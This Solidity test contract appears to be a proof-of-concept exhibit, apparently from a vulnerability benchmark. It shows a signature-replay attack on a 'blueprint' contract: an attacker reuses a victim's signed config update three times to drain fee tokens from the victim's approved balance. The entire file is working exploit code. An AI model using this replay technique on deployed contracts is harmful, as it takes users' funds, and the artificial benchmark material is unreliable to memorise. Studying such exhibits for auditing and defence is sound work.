// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_268_L12_r1 is ExhibitHarness {
    uint256 private constant PK = 0xA11CE;
    uint256 private constant FEE = 1 ether;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        address alice = vm.addr(PK);
        address bob = address(0xB0B);

        _configure();
        _fundAndApprove(alice);

        (bytes32 pid, bytes32 reqId) = _createAgent(alice);
        string memory newConfig = "updated-config";
        bytes memory sig = _sign(pid, newConfig);

        _victim(alice);
        _attacker(bob);
        _protocol(address(blueprint));

        uint256 beforeBal = mockToken.balanceOf(alice);
        vm.startPrank(bob);
        for (uint256 i = 0; i < 3; i++) {
            blueprint.updateWorkerDeploymentConfigWithSig(
                address(mockToken), pid, reqId, newConfig, sig
            );
        }
        vm.stopPrank();

        assertEq(beforeBal - mockToken.balanceOf(alice), FEE * 3, "replay did not drain victim");
    }

    function _configure() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), FEE);
    }

    function _fundAndApprove(address alice) private {
        mockToken.mint(alice, 10 ether);
        vm.prank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createAgent(address alice) private returns (bytes32 pid, bytes32 reqId) {
        pid = bytes32(uint256(0x1234));
        vm.prank(alice);
        reqId = blueprint.createAgentWithToken(
            pid, "proposal", workerAddress, "server", address(mockToken)
        );
    }

    function _sign(bytes32 pid, string memory newConfig) private returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, newConfig, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        return abi.encodePacked(r, s, v);
    }
}
